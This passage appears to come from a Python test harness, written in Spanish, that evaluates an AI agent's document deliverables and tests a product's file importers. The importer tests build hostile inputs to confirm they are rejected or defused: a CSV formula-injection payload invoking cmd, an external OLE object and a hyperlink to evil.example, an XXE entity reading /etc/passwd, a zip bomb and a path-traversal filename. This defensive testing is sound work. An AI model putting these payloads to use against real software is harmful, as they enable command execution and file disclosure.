        cells = [v for s in (r["content"].get("sheets") or [{"rows": r["content"].get("rows", [])}]) for row in s["rows"] for v in row]
        nf = sum(isinstance(v, str) and v.startswith("=") for v in cells)
        extra = f" · fórmulas tras importar: {nf}/{d['expect']['formulas']}"
        ok = False if nf < d["expect"]["formulas"] else ok
    codes = sorted({x["code"] for x in r["report"]["dropped"] + r["report"]["warnings"]})
    return {"check": f"importa_de_vuelta_{fmt}", "ok": ok, "detail": f"texto conservado {ratio * 100:.0f} %{extra}; informe: {codes}" + (f"; faltan {miss[:3]}" if miss else "")}


# ───────────────────────────── un entregable verificado ─────────────────────────────
def verify_deliverable(run, d, art, store, work: Path, sof: Soffice, use_sof: bool, rep: int, model: str, source: str, agent_metrics: dict, csvroot: Path, prefix: str = "",
                       agent_files: list[Path] | None = None, extra_raw: dict | None = None) -> bool:
    oracle = source == "oracle"
    work.mkdir(parents=True, exist_ok=True)
    cid = f"{prefix}{d['id']}#{rep}"
    checks = check_content(art, d, oracle=oracle)
    tags = {"group": d["kind"], "model": model, "task": d["id"], "source": source}
    if d["kind"] == "data":
        try:
            checks += check_data(refresh_data(store, art["id"], csvroot))
        except Exception as exc:                                          # noqa: BLE001
            checks.append({"check": "actualizar_panel", "ok": False, "detail": f"{type(exc).__name__}: {exc}"[:200]})
    native: dict = {}
    fmt_ok: list[bool | None] = []
    silent = declared_n = blocked = 0
    for fmt in sorted(d["fmts"], key=lambda f: f != "pdf"):
        e = export_fmt(store, art["id"], fmt)
        fchecks: list[dict] = []
        info: dict = {}
        rep_ = e["report"] or {}
        if e["err"]:
            is_loss = e["err_cls"] == "ExportError"
            blocked += int(is_loss)
            fchecks.append({"check": "exporta", "ok": False, "detail": ("BLOQUEADA por la verificación del producto (correcto, pero el entregable falla): " if is_loss else "EXCEPCIÓN no prevista: ") + e["err"][:240]})
        else:
            fchecks.append({"check": "exporta", "ok": True, "detail": f"{len(e['data'])} bytes en {e['s']:.2f} s"})
            if fmt in ("docx", "pptx", "xlsx", "pdf", "html", "svg", "png", "csv", "md"):
                fchecks.append({"check": "informe_de_fidelidad", "ok": True if rep_.get("verified") else None, "detail": f"declaradas={rep_.get('declared')} avisos={rep_.get('warnings')}" if rep_ else "sin informe de fidelidad (el formato no lo emite)"})
            c2, info = inspect_format(art, fmt, e["data"], d, work, sof, use_sof, native)
            fchecks += c2
            if fmt in ("docx", "pptx", "xlsx", "pdf"):
                fchecks.append(roundtrip(art, d, fmt, e["data"]))
            lost = [c for c in c2 if c["check"] == "textos_pedidos_en_el_archivo" and c["ok"] is False]
            declared_n += len(rep_.get("declared", []))
            if lost and not rep_.get("declared"):
                silent += 1
        bad = [c for c in fchecks if c["ok"] is False]
        okf = False if bad else (True if any(c["ok"] for c in fchecks) else None)
        fmt_ok.append(okf)
        run.case(f"{cid}:{fmt}", ok=okf, metrics={"tamano_kb": (len(e["data"]) / 1024) if e["data"] else 0, "exportar_s": e["s"], "declaradas": len(rep_.get("declared", [])), "avisos": len(rep_.get("warnings", [])),
                                                   "bloqueada_por_perdida": int(bool(e["err"]) and e["err_cls"] == "ExportError"), "excepcion": int(bool(e["err"]) and e["err_cls"] != "ExportError"),
                                                   **{k: v for k, v in info.items() if isinstance(v, (int, float))}},
                 detail=("; ".join(f"{c['check']}={'OK' if c['ok'] else ('?' if c['ok'] is None else 'FALLA')}" + (f" ({c['detail']})" if c["ok"] is not True and c["detail"] else "") for c in fchecks))[:900],
                 raw=json.dumps({"checks": fchecks, "informe": rep_, "info": info}, ensure_ascii=False, default=str)[:20000], tags={**tags, "group": f"fmt:{fmt}", "kind": d["kind"]})
    for p in agent_files or []:                                       # lo que el AGENTE exportó por su cuenta a la carpeta del proyecto
        fmt = p.suffix.lstrip(".").lower()
        try:
            data = p.read_bytes()
            c2, info = inspect_format(art, fmt, data, d, work, sof, False, native)
            bad = [c for c in c2 if c["ok"] is False]
            run.case(f"{cid}:archivo_del_agente:{fmt}", ok=not bad, metrics={"tamano_kb": len(data) / 1024}, detail="; ".join(f"{c['check']}={'OK' if c['ok'] else 'FALLA'} {c['detail']}" for c in c2 if c["ok"] is not True)[:600] or "ok",
                     tags={**tags, "group": "agente_export", "kind": d["kind"]})
            fmt_ok.append(not bad)
        except Exception as exc:                                      # noqa: BLE001
            run.case(f"{cid}:archivo_del_agente:{fmt}", ok=False, detail=f"{type(exc).__name__}: {exc}", tags={**tags, "group": "agente_export", "kind": d["kind"]})
            fmt_ok.append(False)
    bad_c = [c for c in checks if c["ok"] is False]
    ok = not bad_c and all(x is not False for x in fmt_ok)
    run.case(cid, ok=ok, metrics={**agent_metrics, "exito": int(ok), "perdidas_silenciosas": silent, "perdidas_declaradas": declared_n, "bloqueadas_por_perdida": blocked, "formatos_ok": sum(1 for x in fmt_ok if x), "formatos": len(fmt_ok)},
             detail="; ".join(f"{c['check']}: {c['detail']}" for c in bad_c)[:500] or ("todo conforme" if ok else "fallan formatos (ver casos :formato)"), raw=json.dumps({"checks": checks, **(extra_raw or {})}, ensure_ascii=False, default=str)[:60000], tags=tags)
    return ok


# ───────────────────────────── agente real ─────────────────────────────
run_timeout = [420.0]


def agent_deliver(run, app, store, base: Path, work: Path, sof: Soffice, use_sof: bool, model: str, d: dict, rep: int) -> None:
    folder = base / f"ws_{d['id']}_{rep}"
    folder.mkdir(parents=True, exist_ok=True)
    if d.get("needs_csv"):
        (folder / "ventas.csv").write_text(ventas_csv(), encoding="utf-8")
    fid = app.add_folder(folder)
    before = {a["id"] for a in store.list()}
    try:
        job = app.job(d["prompt"], model, folder_id=fid, approve=lambda ev: True, timeout=run_timeout[0], enable_run_command=False)
    finally:
        app.remove_folder(fid)                                        # límite de 20 carpetas registradas del producto
    m = _r3.job_metrics(job)
    tools = _r3.tool_names(job)
    new = [a for a in store.list() if a["id"] not in before]
    cand = [a for a in new if a["type"] == d["kind"]]
    tags = {"group": d["kind"], "model": model, "task": d["id"], "source": "agente"}
    created = [a["id"] for a in new]
    m = {**m, "artefactos_creados": len(new), "uso_artifact_create": int("artifact_create" in tools), "uso_artifact_check": int("artifact_check" in tools), "uso_artifact_export": int("artifact_export" in tools)}
    raw = {"prompt": d["prompt"], "texto": job["text"], "estado": job["status"], "error": job["error"], "herramientas": tools, "aprobaciones": job["approvals"], "eventos": job["events"][:300], "artefactos": created}
    if not cand and job["status"] == "timeout":
        run.case(f"{d['id']}#{rep}", ok=None, metrics={**m, "exito": 0, "timeout": 1}, detail=f"TIMEOUT tras {run_timeout[0]:.0f} s sin artefacto (no es un fallo de contenido; "
                 f"sube --task-timeout o revisa el modelo); herramientas={tools[:8]}", raw=json.dumps(raw, ensure_ascii=False, default=str)[:60000], tags={**tags, "resultado": "timeout"})
        return
    if not cand:
        run.case(f"{d['id']}#{rep}", ok=False, metrics={**m, "exito": 0}, detail=f"no creó ningún artefacto de tipo {d['kind']} (creó {[a['type'] for a in new]}; estado={job['status']}; herramientas={tools[:8]})", raw=json.dumps(raw, ensure_ascii=False, default=str)[:60000], tags=tags)
        return
    art = store.get(cand[0]["id"])
    files = [p for p in folder.iterdir() if p.is_file() and p.suffix.lstrip(".").lower() in d["fmts"] and p.name != "ventas.csv"]
    verify_deliverable(run, d, art, store, work, sof, use_sof, rep, model, "agente", m, folder, agent_files=files, extra_raw=raw)


def smoke_job(run, app, model: str) -> None:
    job = app.job("Responde solo con la palabra: hola", model, timeout=60.0)
    run.case("humo_agente_http", ok=job["status"] == "done", metrics=_r3.job_metrics(job), detail=f"estado={job['status']} texto={job['text'][:60]!r} {job.get('error') or ''}"[:200], tags={"group": "humo", "model": model})


# ───────────────────────────── importadores con archivos reales y límites ─────────────────────────────
def _png(color=(200, 60, 60), size=(64, 48)) -> bytes:
    from PIL import Image
    im = Image.new("RGB", size, color)
    for x in range(size[0]):
        im.putpixel((x, x % size[1]), (255, 255, 255))
    b = io.BytesIO()
    im.save(b, "PNG")
    return b.getvalue()


def _zip(entries: dict[str, bytes], deflate=True) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED if deflate else zipfile.ZIP_STORED) as z:
        for k, v in entries.items():
            z.writestr(k, v)
    return b.getvalue()


def build_files(work: Path, store) -> dict[str, bytes]:
    from docx import Document
    from docx.opc.constants import RELATIONSHIP_TYPE as RT
    from docx.oxml import parse_xml
    from docx.shared import Inches
    from openpyxl import Workbook
    from pptx import Presentation
    from pptx.util import Inches as PI
    out: dict[str, bytes] = {}
    wb = Workbook()
    ws = wb.active
    ws.title = "Ventas"
    ws.append(["Producto", "Unidades", "Precio", "Importe"])
    for i, (p, u, pr) in enumerate([("Lápiz", 10, 0.5), ("Cuaderno", 4, 2.5), ("Mochila", 2, 20)], 2):
        ws.append([p, u, pr, f"=B{i}*C{i}"])
    ws.append(["Total", None, None, "=SUM(D2:D4)"])
    ws["F1"] = '=IF(B2>5,"alto","bajo")'
    ws.merge_cells("H1:I1")
    ws["C2"].number_format = "0.00 €"
    w2 = wb.create_sheet("Datos")
    w2["A1"] = 7
    w2["B1"] = "=Ventas!D5+Datos!A1"
    b = io.BytesIO()
    wb.save(b)
    out["xlsx_formulas"] = b.getvalue()
    doc = Document()
    doc.add_heading("Informe con imágenes", 1)
    doc.add_paragraph("Primer párrafo con texto importante.")
    for i, col in enumerate([(200, 60, 60), (60, 120, 200)]):
        pth = work / f"img{i}.png"
        pth.write_bytes(_png(col))
        doc.add_picture(str(pth), width=Inches(1.2))
    t = doc.add_table(rows=3, cols=3)
    for r in range(3):
        for c in range(3):
            t.cell(r, c).text = f"celda {r}{c}"
    p = doc.add_paragraph("Enlace: ")
    rid = doc.part.relate_to("http://evil.example/x", RT.HYPERLINK, is_external=True)
    p._p.append(parse_xml(f'<w:hyperlink xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" r:id="{rid}"><w:r><w:t>pulsa aquí</w:t></w:r></w:hyperlink>'))
    b = io.BytesIO()
    doc.save(b)
    out["docx_imagenes"] = b.getvalue()
    pr = Presentation()
    for i in range(3):
        s = pr.slides.add_slide(pr.slide_layouts[1])
        s.shapes.title.text = f"Diapositiva {i + 1}"
        s.placeholders[1].text = f"Viñeta A{i}\nViñeta B{i}"
        s.notes_slide.notes_text_frame.text = f"Nota del orador {i + 1}"
    pth = work / "pp.png"
    pth.write_bytes(_png())
    pr.slides[0].shapes.add_picture(str(pth), PI(6), PI(4), PI(1), PI(1))
    b = io.BytesIO()
    pr.save(b)
    out["pptx_real"] = b.getvalue()
    from app.artifacts import kinds
    from app.artifacts.store import ArtifactStore
    k = kinds.get("docs")
    a = store.create("docs", "Doc con tabla", k.from_markdown(md_doc_tabla(), "Doc con tabla"), actor="oracle")
    out["pdf_tablas"] = store.export(a["id"], "pdf")[0]
    return out


def _try_import(name: str, data: bytes) -> dict:
    from app.artifacts.importers import ImportRejected, import_file
    t0, r0 = time.perf_counter(), rss_mb()
    try:
        r = import_file(name, data)
        return {"res": r, "code": None, "exc": None, "s": time.perf_counter() - t0, "drss": rss_mb() - r0}
    except ImportRejected as exc:
        return {"res": None, "code": exc.code, "exc": None, "s": time.perf_counter() - t0, "drss": rss_mb() - r0, "msg": str(exc)[:160]}
    except Exception as exc:                                              # noqa: BLE001
        return {"res": None, "code": None, "exc": f"{type(exc).__name__}: {exc}"[:200], "s": time.perf_counter() - t0, "drss": rss_mb() - r0}


def importer_cases(run, work: Path) -> None:
    from app.artifacts.importers.common import MAX_FILE_BYTES
    from app.artifacts.store import ArtifactStore
    work.mkdir(parents=True, exist_ok=True)
    store = ArtifactStore(work / "imp_store")
    files = build_files(work, store)

    def case(cid, ok, r, detail, **m):
        run.case(f"imp_{cid}", ok=ok, metrics={"import_s": r["s"], "pico_rss_mb_delta": r["drss"], **m}, detail=detail[:500], tags={"group": "importadores"})

    def codes(r):
        rp = r["res"]["report"]
        return sorted({x["code"] for x in rp["dropped"] + rp["warnings"]})
    r = _try_import("ventas.xlsx", files["xlsx_formulas"])
    if r["res"]:
        c = r["res"]["content"]
        cells = [v for s in (c.get("sheets") or [{"rows": c.get("rows", [])}]) for row in s["rows"] for v in row]
        nf = sum(isinstance(v, str) and v.startswith("=") for v in cells)
        case("xlsx_formulas", nf >= 5, r, f"{nf}/6 fórmulas conservadas (SUM, productos, IF, referencia entre hojas); tipo={r['res']['type']}; informe={codes(r)}", formulas_conservadas=nf)
    else:
        case("xlsx_formulas", False, r, f"rechazado/falló: {r['code'] or r['exc']}")
    r = _try_import("ventas.xlsm", files["xlsx_formulas"])
    case("xlsm_avisa_de_macros", bool(r["res"]) and "macro_format" in codes(r), r, f"informe={codes(r) if r['res'] else r['code'] or r['exc']}")
    r = _try_import("informe.docx", files["docx_imagenes"])
    if r["res"]:
        bl = r["res"]["content"].get("blocks", [])
        imgs, tabs = sum(b.get("type") == "image" for b in bl), sum(b.get("type") == "table" for b in bl)
        dump = json.dumps(r["res"]["content"], ensure_ascii=False)
        declared_img = any("image" in x["code"] or "imagen" in x["code"] or "img" in x["code"] for x in r["res"]["report"]["dropped"] + r["res"]["report"]["warnings"])
        case("docx_imagenes_tablas_enlaces", tabs == 1 and (imgs == 2 or declared_img), r, f"imágenes={imgs}/2 (declaradas como descartadas: {declared_img}); tablas={tabs}/1; texto 'celda 22' "
             f"{'sí' if 'celda 22' in dump else 'NO'}; enlace externo visible en el contenido: {'http://evil.example' in dump}; informe={codes(r)}", imagenes_importadas=imgs, tablas_importadas=tabs)
        if "http://evil.example" in dump:
            run.finding("aviso", "docx importado conserva la URL de un enlace externo en el contenido (como texto). Es dato no confiable: comprobar que la UI no lo hace clicable sin aviso.")
    else:
        case("docx_imagenes_tablas_enlaces", False, r, f"rechazado/falló: {r['code'] or r['exc']}")
    r = _try_import("tabla.pdf", files["pdf_tablas"])
    if r["res"]:
        dump = json.dumps(r["res"]["content"], ensure_ascii=False)
        miss = [x for g in PORTATILES for x in g if _n(x) not in _n(dump)]
        tabs = sum(b.get("type") == "table" for b in r["res"]["content"].get("blocks", []))
        case("pdf_con_tabla", not miss, r, f"faltan {miss[:4]}; tablas detectadas como tabla={tabs} (0 = la tabla llega como texto plano); informe={codes(r)}", tablas_detectadas=tabs)
    else:
        case("pdf_con_tabla", False, r, f"rechazado/falló: {r['code'] or r['exc']}")
    r = _try_import("deck.pptx", files["pptx_real"])
    if r["res"]:
        sl = r["res"]["content"].get("slides", [])
        notes = sum(bool(s.get("notes")) for s in sl)
        case("pptx_real", len(sl) == 3 and notes == 3, r, f"diapositivas={len(sl)}/3 notas={notes}/3; informe={codes(r)}", diapositivas=len(sl))
    else:
        case("pptx_real", False, r, f"rechazado/falló: {r['code'] or r['exc']}")
    r = _try_import("datos.csv", "﻿nombre;edad;ciudad\nAna;31;Zaragoza\nLuis;45;Teruel\n".encode("utf-8"))
    ok = bool(r["res"]) and r["res"]["content"].get("columns") == 3 and len(r["res"]["content"].get("rows", [])) == 3
    case("csv_bom_y_punto_y_coma", ok, r, f"columnas={r['res']['content'].get('columns') if r['res'] else '-'} (esperadas 3); {r['code'] or r['exc'] or ''}")
    evil = 'a,b\n"=HYPERLINK(""http://evil.example"",""x"")","=cmd|\' /C calc\'!A0"\n+1+1,@SUM(1)\n'
    r = _try_import("evil.csv", evil.encode())
    if r["res"]:
        try:
            a = store.create("sheet", "evil", r["res"]["content"], actor="oracle")
            cs = store.export(a["id"], "csv")[0].decode("utf-8")
            xl = store.export(a["id"], "xlsx")[0]
            from openpyxl import load_workbook
            wb = load_workbook(io.BytesIO(xl))
            live = [c.value for ws in wb.worksheets for row in ws.iter_rows() for c in row if c.data_type == "f" and any(w in str(c.value).lower() for w in ("cmd", "hyperlink", "http"))]
            csv_live = [v for row in csv.reader(io.StringIO(cs)) for v in row if v[:1] in ("=", "+", "@", "-") and len(v) > 1 and not v[1:2].isdigit()]
            case("csv_inyeccion_de_formulas", not live and not csv_live, r, f"fórmulas peligrosas vivas en xlsx={live}; celdas peligrosas en csv={csv_live}")
        except Exception as exc:                                          # noqa: BLE001
            case("csv_inyeccion_de_formulas", False, r, f"{type(exc).__name__}: {exc}")
    else:
        case("csv_inyeccion_de_formulas", bool(r["code"]), r, f"rechazado: {r['code'] or r['exc']}")
    # enlaces/objetos externos y XXE
    base = files["docx_imagenes"]
    with zipfile.ZipFile(io.BytesIO(base)) as z:
        parts = {n: z.read(n) for n in z.namelist()}
    p2 = dict(parts)
    rels = p2["word/_rels/document.xml.rels"].decode()
    p2["word/_rels/document.xml.rels"] = rels.replace("</Relationships>", '<Relationship Id="rIdOle" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="http://evil.example/o.bin" TargetMode="External"/></Relationships>').encode()
    r = _try_import("ole.docx", _zip(p2))
    case("docx_objeto_externo", bool(r["res"]) and any("ole" in c.lower() or "extern" in c.lower() or "enlace" in c.lower() for c in codes(r)), r, f"informe={codes(r) if r['res'] else r['code'] or r['exc']}")
    p3 = dict(parts)
    p3["word/document.xml"] = b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]>' + parts["word/document.xml"].split(b"?>", 1)[-1].replace(b"<w:body>", b"<w:body>&x;", 1)
    r = _try_import("xxe.docx", _zip(p3))
    case("lim_xxe", r["code"] == "xxe", r, f"código={r['code']} excepción={r['exc']}")
    # límites
    r = _try_import("grande.docx", b"PK\x03\x04" + b"\0" * (MAX_FILE_BYTES + 1024))
    case("lim_tamano", r["code"] == "too_large", r, f"código={r['code']} excepción={r['exc']}")
    r = _try_import("bomba.docx", _zip({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"\0" * (45 * 1024 * 1024)}))
    case("lim_bomba_zip", r["code"] in ("zip_bomb", "too_large") and r["s"] < 10 and r["drss"] < 300, r, f"código={r['code']} excepción={r['exc']} {r['s']:.1f} s, pico +{r['drss']:.0f} MB")
    r = _try_import("muchas.docx", _zip({f"w/{i}.xml": b"x" for i in range(2500)}))
    case("lim_muchas_entradas", r["code"] in ("zip_bomb", "too_large", "corrupt", "invalid") and not r["exc"], r, f"código={r['code']} excepción={r['exc']}")
    from pypdf import PdfReader, PdfWriter
    w = PdfWriter()
    for pg in PdfReader(io.BytesIO(files["pdf_tablas"])).pages:
        w.add_page(pg)
    w.encrypt("secreto")
    b = io.BytesIO()
    w.write(b)
    r = _try_import("cifrado.pdf", b.getvalue())
    case("lim_pdf_cifrado", r["code"] == "encrypted", r, f"código={r['code']} excepción={r['exc']}")
    bad = [(_try_import(f"roto.{e}", os.urandom(4096)), e) for e in ("docx", "xlsx", "pptx", "pdf")]
    exc = [e for r2, e in bad if r2["exc"] or r2["res"]]
    case("lim_corruptos", not exc, bad[0][0], f"{len(bad) - len(exc)}/4 rechazados con ImportRejected; sin controlar: {exc}")
    r = _try_import("programa.exe", b"MZ" + b"\0" * 100)
    ok1 = r["code"] == "unsupported"
    r2 = _try_import("pagina.html", b"<script>1</script>")
    case("lim_extension_no_admitida", ok1 and r2["code"] == "unsupported", r, f".exe={r['code']} .html={r2['code']}")
    r = _try_import("grande.csv", b"a,b\n" + b"1,2\n" * (2 * 1024 * 1024))
    case("lim_csv_grande", r["code"] == "too_large", r, f"código={r['code']} excepción={r['exc']} ({8} MB)")
    r = _try_import("../../etc/passwd/..\\informe.docx", files["docx_imagenes"])
    t = r["res"]["title"] if r["res"] else ""
    case("nombre_con_rutas_no_ensucia_el_titulo", bool(r["res"]) and "/" not in t and "\\" not in t and ".." not in t, r, f"título={t!r}")
    slow = [c for c in run.cases if c["case_id"].startswith("imp_") and c["metrics"].get("import_s", 0) > 5]
    for c in slow:
        run.finding("aviso", f"importador lento: {c['case_id']} tardó {c['metrics']['import_s']:.1f} s (>5 s). Regla: un límite debe cortar antes de abrir el archivo.")


def product_limit_cases(run, work: Path) -> None:
    """Límites conocidos del producto que el agente puede tropezar: deben dar un error CLARO, no una excepción."""
    from app.artifacts.store import ArtifactStore
    work.mkdir(parents=True, exist_ok=True)
    st = ArtifactStore(work / "lim_store")
    a = st.create("design", "svg sin capas", {"tokens": {}, "artboards": [{"id": "a1", "name": "x", "kind": "svg", "width": 400, "height": 300, "source": SVG}]}, actor="oracle")
    e = export_fmt(st, a["id"], "png")
    clear = e["err_cls"] == "ExportError" and "zip" in (e["err"] or "")
    run.case("lim_design_png_sin_capas_da_error_claro", ok=clear, detail=f"{e['err_cls']}: {(e['err'] or '')[:160]}", tags={"group": "limites_producto"})
    run.finding("info", "design: la descripción de `artifact_export` anuncia png/pdf para todo diseño, pero solo valen con artboards con capas (un SVG suelto da ExportError claro que remite al zip). Hook de producto: decirlo en `export_description()`.")


# ───────────────────────────── análisis ─────────────────────────────
def analyze(run, models: list[str]) -> None:
    deliv = [c for c in run.cases if "task" in c["tags"] and ":" not in c["case_id"] and not c["case_id"].startswith(("verificador_", "imp_", "humo")) and c["tags"].get("source") == "agente"]
    rows = ["| modelo | entregable | éxito | IC95 Wilson | turnos | llamadas | tokens | s | err.herr. |", "|---|---|---|---|---|---|---|---|---|"]
    for mdl in models:
        cs = [c for c in deliv if c["tags"]["model"] == mdl]
        by: dict[str, list[dict]] = {}
        for c in cs:
            by.setdefault(c["tags"]["task"], []).append(c)
        for t, gc in sorted(by.items()):
            k = sum(1 for c in gc if c["ok"])
            lo, hi = rt.wilson(k, len(gc))
            avg = lambda key: sum(c["metrics"].get(key, 0) for c in gc) / len(gc)         # noqa: E731
            rows.append(f"| {mdl} | {t} | {k}/{len(gc)} | {lo * 100:.0f}–{hi * 100:.0f} % | {avg('turnos'):.1f} | {avg('llamadas_herramienta'):.1f} | {avg('tokens_total'):.0f} | {avg('tiempo_s'):.0f} | {avg('errores_herramienta'):.1f} |")
        n_to = sum(1 for c in cs if c["tags"].get("resultado") == "timeout")
        if n_to:
            run.finding("aviso", f"{mdl}: {n_to}/{len(cs)} entregables con TIMEOUT (no cuentan como fallo de contenido). Si son >50 %, el modelo es demasiado lento para esta tarea en esta máquina.")
        cs = [c for c in cs if c["tags"].get("resultado") != "timeout"]     # los timeouts se evalúan aparte
        if cs and not run.fake:
            k = sum(1 for c in cs if c["ok"])
            rate = k / len(cs)
            if rate < 0.5:
                run.finding("alarma", f"{mdl}: solo {k}/{len(cs)} entregables correctos ({rate * 100:.0f} %). Regla: <50 % = no ofrecer a este modelo la herramienta de artefactos (o reducir tipos).")
            elif rate < 0.7:
                run.finding("aviso", f"{mdl}: {rate * 100:.0f} % de entregables correctos (<70 %). Mirar qué entregable falla (columna raw: herramientas usadas y texto).")
            noc = sum(1 for c in cs if not c["metrics"].get("uso_artifact_create"))
            if noc:
                run.finding("aviso", f"{mdl}: {noc}/{len(cs)} tareas sin llamar a artifact_create (respondió en texto). Regla: >20 % = reforzar la descripción de la herramienta o el enrutado por intención.")
            chk = [c for c in cs if c["tags"]["task"] == "deck_largo"]
            if chk and not any(c["metrics"].get("uso_artifact_check") for c in chk):
                run.finding("aviso", f"{mdl}: nunca usó artifact_check aunque se le pidió en deck_largo.")
    if len(rows) > 2:
        run.section("Entregables del agente por modelo", "\n".join(rows))
    fm: dict[str, list[dict]] = {}
    for c in run.cases:
        if c["tags"].get("group", "").startswith("fmt:"):
            fm.setdefault(c["tags"]["group"][4:], []).append(c)
    frows = ["| formato | casos | ok | declaradas (media) | bloqueadas | excepciones | tamaño KB | export s | pág. soffice |", "|---|---|---|---|---|---|---|---|---|"]
    for f, cs in sorted(fm.items()):
        ev = [c for c in cs if c["ok"] is not None]
        k = sum(1 for c in ev if c["ok"])
        mean = lambda key: sum(c["metrics"].get(key, 0) for c in cs) / len(cs)            # noqa: E731
        sp = [c["metrics"]["soffice_paginas"] for c in cs if "soffice_paginas" in c["metrics"]]
        frows.append(f"| {f} | {len(cs)} | {k}/{len(ev)} | {mean('declaradas'):.1f} | {sum(c['metrics'].get('bloqueada_por_perdida', 0) for c in cs)} | {sum(c['metrics'].get('excepcion', 0) for c in cs)} | {mean('tamano_kb'):.0f} | {mean('exportar_s'):.2f} | {','.join(str(x) for x in sp) or '-'} |")
    if len(frows) > 2:
        run.section("Exportaciones verificadas por formato (todas las fuentes)", "\n".join(frows))
    imp = [c for c in run.cases if c["case_id"].startswith("imp_")]
    if imp:
        run.section("Importadores y límites", "| caso | ok | s | pico RSS +MB | detalle |\n|---|---|---|---|---|\n" + "\n".join(
            f"| {c['case_id'][4:]} | {'sí' if c['ok'] else ('NO' if c['ok'] is False else '?')} | {c['metrics'].get('import_s', 0):.2f} | {c['metrics'].get('pico_rss_mb_delta', 0):.0f} | {str(c['detail'])[:110].replace('|', '/')} |" for c in imp))
    all_exp = [c for cs in fm.values() for c in cs]
    sil = sum(c["metrics"].get("perdidas_silenciosas", 0) for c in run.cases if c["tags"].get("task") and ":" not in c["case_id"])
    if sil:
        run.finding("alarma", f"{sil} exportaciones con texto de lo pedido AUSENTE sin pérdida declarada (pérdida silenciosa). Es el fallo que ART2-003 debía impedir: revisar `export_fidelity.finish`.")
    exc = [c for c in all_exp if c["metrics"].get("excepcion")]
    for c in exc[:5]:
        run.finding("alarma", f"{c['case_id']}: excepción no prevista al exportar ({str(c['detail'])[:120]}). Una exportación debe dar ExportError o archivo verificado, nunca un 500.")
    blocked = [c for c in all_exp if c["metrics"].get("bloqueada_por_perdida")]
    if blocked:
        run.finding("aviso", f"{len(blocked)} exportaciones bloqueadas por pérdida no declarada (el producto se negó a entregar): " + "; ".join(c["case_id"] for c in blocked[:4]) + ". Decidir si es un contenido imposible o una pérdida que conviene declarar.")
    for c in all_exp:
        for part in str(c["detail"]).split("; "):
            if part.startswith(("soffice_una_pagina_por_diapositiva=FALLA", "paginas_docx_soffice_vs_pdf_nativo=FALLA", "soffice_textos_en_el_pdf=FALLA", "xlsx_formulas_recalculadas_con_soffice=FALLA", "importa_de_vuelta")) and "FALLA" in part:
                run.finding("aviso", f"{c['case_id']}: {part[:170]}")
    nofid: dict[str, set] = {}
    notitle: set = set()
    for c in all_exp:
        det = str(c["detail"])
        if "informe_de_fidelidad=?" in det:
            nofid.setdefault(c["tags"].get("kind", "?"), set()).add(c["tags"]["group"][4:])
        if "titulo_en_el_archivo=?" in det:
            notitle.add(c["tags"]["group"][4:])
    if nofid:
        run.finding("aviso", "exportaciones SIN informe de fidelidad (sin huella ni pérdidas declaradas): " + "; ".join(f"{k}: {', '.join(sorted(v))}" for k, v in sorted(nofid.items())) + ". Hook de producto: llamar a `export_fidelity.finish` también en sheet/data/page (hoy solo docs, slides, whiteboard y design).")
    if notitle:
        run.finding("aviso", f"el título del artefacto no aparece en el archivo exportado ({', '.join(sorted(notitle))}). Hook de producto: incluir el título como encabezado de nivel 1 o declararlo como pérdida.")
    imgs = [c for c in run.cases if c["case_id"] == "imp_docx_imagenes_tablas_enlaces"]
    if imgs and imgs[0]["metrics"].get("imagenes_importadas") == 0:
        run.finding("info", "el importador de docx descarta las imágenes (lo declara en el informe: code image). Si «empezar desde un archivo real» importa, valorar conservarlas como activos.")
    pdft = [c for c in run.cases if c["case_id"] == "imp_pdf_con_tabla"]
    if pdft and pdft[0]["metrics"].get("tablas_detectadas") == 0:
        run.finding("info", "el importador de PDF no reconstruye tablas (llegan como texto plano): el texto se conserva, la estructura no.")
    for c in run.cases:
        if c["case_id"].startswith("imp_") and c["ok"] is False:
            run.finding("alarma" if c["case_id"].startswith(("imp_lim_", "imp_csv_inyeccion")) else "aviso", f"{c['case_id']}: {str(c['detail'])[:160]}")
    for c in run.cases:
        if c["case_id"].startswith("verificador_") and c["ok"] is False and not c["metrics"].get("bloqueadas_por_perdida"):
            run.finding("alarma", f"el verificador {c['case_id']} falla con el artefacto de referencia ({str(c['detail'])[:140]}): sus resultados no son fiables.")
    big = [c for c in run.cases if c["case_id"].endswith(":pdf") and c["metrics"].get("bloqueada_por_perdida") and c["tags"].get("kind") == "docs"]
    for c in big[:1]:
        run.finding("alarma", f"{c['case_id']}: un documento largo NO se puede exportar a PDF. Causa verificada: la comprobación `export_fidelity` busca cada párrafo como texto contiguo y, cuando un párrafo cruza el salto de página, pypdf intercala el número de página/cabecera en medio, así que da «pérdida no declarada» aunque el PDF esté bien. "
                                    "Hook de producto: en `export_fidelity.extract_text('pdf')` quitar las líneas de cabecera/pie (`master_footer`) o comparar sin ellas; un caso mínimo es 3 secciones de 10 párrafos de 40 palabras (artifacts_real, entregable doc_largo).")
    if not run.findings:
        run.finding("info", "sin alarmas con las reglas actuales.")
    run.finding("info", "Regla de lectura: «éxito» = tipo correcto + lo pedido en el artefacto + TODOS los formatos exportados verificados (los avisos «?» no cuentan como fallo). Una exportación bloqueada es mejor que una con pérdida silenciosa, pero ambas hacen fallar el entregable.")


# ───────────────────────────── main ─────────────────────────────
def select(profile: str, only: str | None) -> list[dict]:
    ds = deliverables()
    if only:
        want = {x.strip() for x in only.split(",")}
        return [d for d in ds if d["id"] in want or d["kind"] in want]
    return [d for d in ds if d["quick"]] if profile == "quick" else ds


def main(argv=None) -> int:
    def extra(p):
        p.add_argument("--app-url", default=None, help="usar una app ya levantada (debe ver las carpetas del banco)")
        p.add_argument("--only", default=None, help="ids o tipos separados por comas")
        p.add_argument("--no-soffice", action="store_true")
        p.add_argument("--task-timeout", type=float, default=420.0)

    def body(run, env, args, models):
        base = Path(tempfile.mkdtemp(prefix="artifacts_real_", dir=os.environ.get("TMPDIR") or None))
        home = base / "home"
        home.mkdir()
        os.environ["HOME"] = str(home)
        os.environ["ANDROMEDA_DATA_DIR"] = str(base / "app" / "data")
        run_timeout[0] = min(args.task_timeout, 25.0) if args.fake else args.task_timeout
        from app.artifacts import store as _s                          # noqa: F401  (registra los tipos)
        from app.artifacts.store import ArtifactStore
        ds = select(args.profile, args.only)
